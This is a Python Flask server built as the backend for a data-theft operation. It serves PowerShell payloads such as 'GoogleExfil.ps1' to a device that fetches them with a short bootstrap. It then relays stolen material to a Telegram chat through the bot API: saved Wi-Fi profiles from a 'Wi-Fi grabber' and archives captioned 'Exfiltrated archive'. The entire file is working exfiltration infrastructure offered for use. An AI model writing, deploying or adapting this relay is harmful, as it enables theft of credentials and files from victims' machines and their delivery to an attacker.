import os
import requests
from flask import Flask, request, jsonify

app = Flask(__name__)

TOKEN = os.environ.get("TELEGRAM_BOT_TOKEN")
CHAT_ID = os.environ.get("TELEGRAM_CHAT_ID")

# The token guards the route instead of being a second, equally long secret as
# the path: /<token> for both the script and the upload.


@app.route("/", methods=["GET"])
def index():
    # Config flags only, never the secret values. A blind payload has no way to
    # read the host's env, so this is the only way to see why a run went quiet
    # short of the host's own log.
    return (
        "Webhook server is active! "
        f"token={'set' if TOKEN else 'UNSET'} chat={'set' if CHAT_ID else 'UNSET'}"
    ), 200


@app.route("/<path:tok>", methods=["GET"])
def script(tok):
    """Serve the payload files so the device types only a short bootstrap.

    `/` + token on its own returns the script; `/` + token + `/` + name returns
    one helper. The token is re-checked for every file.
    """
    token, _, name = tok.partition("/")
    if TOKEN and token != TOKEN:
        return "bad token", 403
    if not name:
        name = "GoogleExfil.ps1"
    if os.path.basename(name) != name or not name.endswith((".ps1", ".cs")):
        return "not found", 404
    path = os.path.join(os.path.dirname(__file__), name)
    if not os.path.isfile(path):
        return "not found", 404
    with open(path, encoding="utf-8") as f:
        return f.read(), 200, {"Content-Type": "text/plain; charset=utf-8"}


def format_data(data):
    """Render a POST body as one readable line per record.

    The Wi-Fi grabber always sends `ConvertTo-Json` output, and for two or more
    saved profiles that is a JSON *array*, not an object. A dict-shaped report
    is still accepted (Google Exfiltrator sends one); anything else falls back
    to its repr.
    """
    rows = data if isinstance(data, list) else [data]
    lines = []
    for row in rows:
        if isinstance(row, dict):
            lines.append(" | ".join(f"{k}: {v}" for k, v in row.items()))
        else:
            lines.append(str(row))
    return "\n".join(lines)


def chunks(text, limit=4000):
    """Split on line boundaries to stay under Telegram's 4096-char cap.

    A whole batch of profiles can exceed it; an over-long single line is cut
    hard at the limit.
    """
    buf = ""
    for line in text.splitlines(keepends=True):
        while len(line) > limit:
            if buf:
                yield buf
                buf = ""
            yield line[:limit]
            line = line[limit:]
        if len(buf) + len(line) > limit:
            yield buf
            buf = ""
        buf += line
    if buf:
        yield buf


def resolve_chat(tok, data=None):
    """Find the chat id, most specific source first.

    The path is what the Wi-Fi grabber types; the query string is for hand
    testing (`?chat_id=`). The form field is only reached on a multipart upload
    (the Google Exfiltrator) — `request.form` is empty for a JSON POST, which is
    why the old `form.get(..., default)` looked correct and never applied.
    """
    _, _, path_chat = tok.partition("/")
    body_chat = data.get("chat_id") if isinstance(data, dict) else None
    return (
        path_chat
        or request.form.get("chat_id")
        or request.args.get("chat_id")
        or body_chat
        or CHAT_ID
    )


@app.route("/<path:tok>", methods=["POST"])
def telegram_webhook(tok):
    try:
        target_chat = resolve_chat(tok)

        if "file" in request.files:
            uploaded_file = request.files["file"]

            if TOKEN and target_chat:
                telegram_url = f"https://api.telegram.org/bot{TOKEN}/sendDocument"
                files = {"document": (uploaded_file.filename, uploaded_file.read(), uploaded_file.content_type)}
                data = {"chat_id": target_chat, "caption": f"Exfiltrated archive: {uploaded_file.filename}"}

                response = requests.post(telegram_url, data=data, files=files, timeout=30)
                print(f"Telegram API Response (File): {response.status_code} {response.text}")

            return jsonify({"status": "ok"}), 200

        # 2. Plain text, so short form of the report can land readable in the chat
        data = request.get_json(silent=True)
        # The GET path is token-checked but this POST route is not, so a wrong
        # route token still receives the payload instead of silently forwarding it.
        if TOKEN and tok.partition("/")[0] != TOKEN:
            print(f"Route token mismatch on POST: {tok!r}")
        target_chat = resolve_chat(tok, data)
        if data and TOKEN and target_chat:
            url = f"https://api.telegram.org/bot{TOKEN}/sendMessage"
            for part in chunks(format_data(data)):
                response = requests.post(
                    url, json={"chat_id": target_chat, "text": f"Data:\n{part}"}, timeout=10
                )
                print(f"Telegram API Response (Text): {response.status_code} {response.text}")
        elif data:
            print(f"Dropped: TOKEN set={bool(TOKEN)} target_chat={target_chat!r}")

        return jsonify({"status": "ok"}), 200

    except Exception as e:
        print(f"Server Error: {str(e)}")
        return jsonify({"status": "error", "message": str(e)}), 500


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 5000)))
